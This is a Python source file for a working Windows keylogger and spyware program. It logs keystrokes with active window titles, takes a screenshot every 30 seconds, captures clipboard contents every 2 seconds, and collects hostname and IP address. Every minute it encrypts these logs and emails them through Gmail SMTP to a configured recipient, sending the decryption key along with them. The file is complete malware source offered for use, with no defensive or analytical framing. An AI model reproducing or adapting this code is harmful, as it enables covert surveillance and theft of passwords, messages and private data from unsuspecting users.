import socket, time, datetime, os, threading, clipboard, pyautogui, platform
import tarfile, ctypes
from dotenv import load_dotenv
from pynput import keyboard
from Crypto.Cipher import AES
from Crypto import Random
from Crypto.Random import get_random_bytes
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import smtplib

# Load environment variables
load_dotenv(dotenv_path="Config.env")  # Loads Config.env

email_address = os.getenv("EMAIL_USER")
email_password = os.getenv("EMAIL_PASSWORD")
to_address = os.getenv("EMAIL_RECIPIENT")

if not all([email_address, email_password, to_address]):
    print("Error: Missing email credentials in .env file!")
    exit(1)

def symmetric_encrypt(data, key):
    iv = Random.get_random_bytes(16)
    cipher = AES.new(key, AES.MODE_CFB, iv, segment_size=128)
    return iv + cipher.encrypt(data)

# Symmetric key for local encryption
symmetric_key = get_random_bytes(16)  # Generate 128-bit random key
with open("key.bin", "wb") as key_file:
    key_file.write(symmetric_key)

# Function to send email
def send_email(filename, attachment):
    msg = MIMEMultipart()
    msg['From'] = email_address
    msg['To'] = to_address
    msg['Subject'] = "Keylogger Report"
    
    body = "Encrypted logs attached"
    msg.attach(MIMEText(body, 'plain'))
    
    with open(attachment, "rb") as f:
        p = MIMEBase('application', 'octet-stream')
        p.set_payload(f.read())
    
    encoders.encode_base64(p)
    p.add_header('Content-Disposition', "attachment; filename= %s" % filename)
    msg.attach(p)
    
    server = smtplib.SMTP('smtp.gmail.com', 587)
    server.starttls()
    server.login(email_address, email_password)
    server.sendmail(email_address, to_address, msg.as_string())
    server.quit()

# Function to copy clipboard data to a file
def copy_clipboard():
    file_path = "clipboard.txt"
    try:
        pasted_data = clipboard.paste()
        with open(file_path, "a") as f:
            f.write(f"Clipboard Data ({datetime.datetime.now()}): \n" + pasted_data + "\n")
    except Exception as e:
        with open(file_path, "a") as f:
            f.write(f"Clipboard could not be copied. Exception: {e}\n")

# Function to gather system information and write to file
def gather_system_information():
    with open("system_info.txt", "w") as f:
        hostname = socket.gethostname()
        ip_address = socket.gethostbyname(hostname)

        # Write system information
        f.write(f"System Information:\n")
        f.write(f"Hostname: {hostname}\n")
        f.write(f"IP Address: {ip_address}\n")
        f.write(f"Processor: {platform.processor()}\n")
       

# Function to capture a screenshot
def capture_screenshot():
    while True:
        screenshot = pyautogui.screenshot()
        folder_path = "screenshots"
        os.makedirs(folder_path, exist_ok=True)
        screenshot.save(os.path.join(folder_path, f"screenshot_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.png"))
        time.sleep(30)  # Capture a screenshot every 30 seconds

# Function to write keylogger data to a file
def write_file(key):
    with open("keylogger.txt", "a", encoding='utf-8') as f:
        f.write(f"{key} ")

# Function to write only letters to another keylogger file
def write_letters_file(key):
    with open("keylogger_letters.txt", "a", encoding='utf-8') as f:
        f.write(f"{key}")

# Keylogger event handlers
keys = set()
stop_keylogger = False
current_window_title = ""

def on_press(key):
    global keys, stop_keylogger, current_window_title
    keys.add(key)

    # Get current window title
    user32 = ctypes.windll.user32
    hwnd = user32.GetForegroundWindow()
    length = user32.GetWindowTextLengthW(hwnd)
    buff = ctypes.create_unicode_buffer(length + 1)
    user32.GetWindowTextW(hwnd, buff, length + 1)
    new_window_title = buff.value

    # Log window change
    if new_window_title != current_window_title:
        write_file(f"\n[Window: {new_window_title}]\n")
        current_window_title = new_window_title

    try:
        if hasattr(key, 'char') and key.char is not None:
            write_file(key.char)
            write_letters_file(key.char)
        elif key in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r]:
            write_file("Ctrl")
        elif key == keyboard.Key.shift:
            write_file("Shift")
        elif key == keyboard.Key.enter:
            write_file("Enter\n")
        elif key == keyboard.Key.backspace:
            write_file("Backspace")
        elif key == keyboard.Key.tab:
            write_file("Tab")
        elif key == keyboard.Key.space:
            write_file("Space")
            write_letters_file(" ")
        elif key in [keyboard.Key.alt_l, keyboard.Key.alt_r]:
            write_file("Alt")
        elif key == keyboard.Key.caps_lock:
            write_file("CapsLock")
        elif key == keyboard.Key.num_lock:
            write_file("NumLock")
        elif key == keyboard.Key.up:
            write_file("UpArrow")
        elif key == keyboard.Key.down:
            write_file("DownArrow")
        elif key == keyboard.Key.left:
            write_file("LeftArrow")
        elif key == keyboard.Key.right:
            write_file("RightArrow")
        elif key == keyboard.Key.delete:
            write_file("Delete")
        elif key == keyboard.Key.esc:
            write_file("Esc")
            # Detect ANY Shift or Ctrl key pressed
            shift_pressed = any(k in [keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r] for k in keys)
            ctrl_pressed = any(k in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r] for k in keys)
            if shift_pressed or ctrl_pressed:
                stop_keylogger = True
                return False  # Stop the listener
        elif key in [keyboard.Key.numpad0, keyboard.Key.numpad1, keyboard.Key.numpad2,
                keyboard.Key.numpad3, keyboard.Key.numpad4, keyboard.Key.numpad5,
                keyboard.Key.numpad6, keyboard.Key.numpad7, keyboard.Key.numpad8,
                keyboard.Key.numpad9]:
            num = key.name.replace("numpad", "")
            write_file(f"Numpad{num}")
        else:
            write_file(f"SpecialKey({key})")
    except AttributeError:
        write_file(f"SpecialKey({key})")

def on_release(key):
    global keys
    if key in keys:
        keys.remove(key)

# Function to run clipboard copying every 2 seconds
def clipboard_thread():
    previous_data = ""
    while True:
        try:
            current_data = clipboard.paste()
            if current_data != previous_data:
                with open("clipboard.txt", "a", encoding='utf-8') as f:
                    f.write(f"Clipboard Data ({datetime.datetime.now()}): \n" + current_data + "\n")
                previous_data = current_data
        except Exception as e:
            with open("clipboard.txt", "a", encoding='utf-8') as f:
                f.write(f"Clipboard could not be copied. Exception: {e}\n")
        time.sleep(2)  # Check clipboard every 2 seconds

# Function to encrypt files locally after 1 minutes
def encrypt_files():
    files_to_encrypt = ["system_info.txt", "keylogger.txt", "keylogger_letters.txt", "clipboard.txt"]
    for file in files_to_encrypt:
        try:
            with open(file, "rb") as f:
                data = f.read()
            encrypted_data = symmetric_encrypt(data, symmetric_key)
            with open(file + ".enc", "wb") as f:
                f.write(encrypted_data)
            os.remove(file)
        except FileNotFoundError:
            continue

def encrypt_screenshots_folder():
    folder_path = "screenshots"
    tar_file = "screenshots.tar.gz"
    
    with tarfile.open(tar_file, "w:gz") as tar:
        tar.add(folder_path, arcname=os.path.basename(folder_path))
    
    with open(tar_file, "rb") as f:
        data = f.read()
    
    encrypted_data = symmetric_encrypt(data, symmetric_key)
    
    with open(tar_file + ".enc", "wb") as f:
        f.write(encrypted_data)
    
    os.remove(tar_file)

def encrypt_and_send():
    while True:
        time.sleep(60)  # Wait 1 minute first
        encrypt_files()
        encrypt_screenshots_folder()
        send_email("system_info.txt.enc", "system_info.txt.enc")
        send_email("keylogger.txt.enc", "keylogger.txt.enc")
        send_email("keylogger_letters.txt.enc", "keylogger_letters.txt.enc")
        send_email("clipboard.txt.enc", "clipboard.txt.enc")
        send_email("screenshots.tar.gz.enc", "screenshots.tar.gz.enc")
        send_email("key.bin", "key.bin")

        # Cleanup old encrypted files
        for f in ["keylogger.txt.enc", 
                "keylogger_letters.txt.enc", "clipboard.txt.enc",
                "screenshots.tar.gz.enc"]:
            try: os.remove(f)
            except: pass

# Gather initial system and network information, browser history, and connected devices
gather_system_information()

# Create and start clipboard thread
clipboard_thread = threading.Thread(target=clipboard_thread, daemon=True)
clipboard_thread.start()

# Create and start screenshot thread
screenshot_thread = threading.Thread(target=capture_screenshot, daemon=True)
screenshot_thread.start()

# Start keylogger with multi-threading for faster capture
keylogger_listener = keyboard.Listener(on_press=on_press, on_release=on_release)
keylogger_listener.start()

# Encrypt files locally and send them via email after 1 minute
encryption_thread = threading.Thread(target=encrypt_and_send, daemon=True)
encryption_thread.start()

# Keep the main thread running to allow the keylogger and other threads to operate
try:
    while not stop_keylogger:
        time.sleep(0.5)
finally:
    keylogger_listener.stop()
    print("Keylogger stopped.")